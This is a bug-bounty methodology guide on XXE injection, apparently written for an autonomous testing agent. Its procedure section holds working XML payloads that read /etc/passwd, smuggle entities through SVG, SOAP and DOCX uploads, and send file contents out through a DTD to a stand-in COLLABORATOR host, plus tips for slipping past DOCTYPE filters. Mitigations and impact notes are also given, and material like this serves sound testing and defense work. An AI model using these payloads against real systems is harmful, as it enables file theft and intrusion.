# XML External Entity (XXE) Injection

**Category:** Web Application
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: permission to send HTTP/DNS callbacks to own infrastructure.
- Legal note: [Reference to program's authorized testing policy]

## 2. Overview
XML External Entity (XXE) injection exploits insecure XML parsers that process external entities. Attackers can read local files, perform SSRF, cause denial of service (Billion Laughs), or exfiltrate data via out-of-band (OOB) channels. XXE is commonly found in SOAP endpoints, SVG uploads, DOCX/DXF parsers, and XML-RPC APIs. The vulnerability arises when DTD processing and external entity resolution are enabled.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| XXEinjector | latest | From GitHub release | [GitHub](https://github.com/enjoiz/XXEinjector) |
| Burp Suite | 2023.1+ | Download from site | [PortSwigger](https://portswigger.net/burp) |
| python3 | 3.8+ | `apt install python3` | [python.org](https://python.org) |

## 4. Step-by-Step Procedure

### 4.1 — Classic XXE File Read
Inject into an XML body:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

### 4.2 — Blind XXE OOB (HTTP Exfil)
Set up a listener on your VPS, then send:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://COLLABORATOR/xxe">
  %xxe;
]>
<root>data</root>
```

Exfiltrate file contents via parameter entity:

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://COLLABORATOR/xxe.dtd">
  %dtd;
  %send;
]>
```

**xxe.dtd** (hosted on your server):
```xml
<!ENTITY % send SYSTEM "http://COLLABORATOR/?data=%file;">
```

### 4.3 — XXE via SVG Upload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text font-size="20" x="10" y="20">&xxe;</text>
</svg>
```

### 4.4 — XXE in DOCX / DXF / PDF Parsers
- **DOCX:** Decompile `.docx` (ZIP), inject XXE into `word/document.xml`, re-zip, upload.
- **DXF:** Inject DOCTYPE declaration at the top of the DXF file before the `SECTION` entity.
- **PDF (FOP/XSL-FO):** Inject XXE into XML data passed through XSL-FO transformers.

### 4.5 — XXE in SOAP / XML-RPC
```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Header/>
  <soap:Body>
    <!DOCTYPE foo [
      <!ENTITY xxe SYSTEM "file:///etc/passwd">
    ]>
    <getUser>&xxe;</getUser>
  </soap:Body>
</soap:Envelope>
```

> **Tip:** If the parser blocks `<!DOCTYPE`, try `CDATA` wrapping, use error-based XXE, or try parameter entities (`%`) for blind exfil.

## 5. Verification & Validation
- **File read:** Response body contains the target file's contents.
- **Blind OOB:** Collaborator or VPS logs show the HTTP/DNS callback with exfiltrated data.
- **Error-based:** Error message includes file contents.

**Sample output (redacted):**
```
GET /?data=cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo=
```

## 6. Impact Assessment
- **CWE:** CWE-611 (Improper Restriction of XML External Entity Reference)
- **CVSS v3.1:** 8.6 (High) — reading sensitive files; 9.1 (Critical) if SSRF to internal systems
- **Real-world consequences:** SSRF to cloud metadata endpoints, credential disclosure, internal network scanning.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Disable DTD processing (`setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`); disable external entity resolution.
- **Long-term:** Use JSON or other non-XML formats; use a minimal XML parser with external entities off by default.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.6 | Prove impact beyond technically possible — require deterministic file read with real content |

## 9. References
[^1]: OWASP XXE — https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing
[^2]: PortSwigger XXE — https://portswigger.net/web-security/xxe
[^3]: XXE OOB Research (A. Ribeiro) — https://blog.netspi.com/xxe-out-of-band-data-exfiltration/
[^4]: XXEinjector — https://github.com/enjoiz/XXEinjector
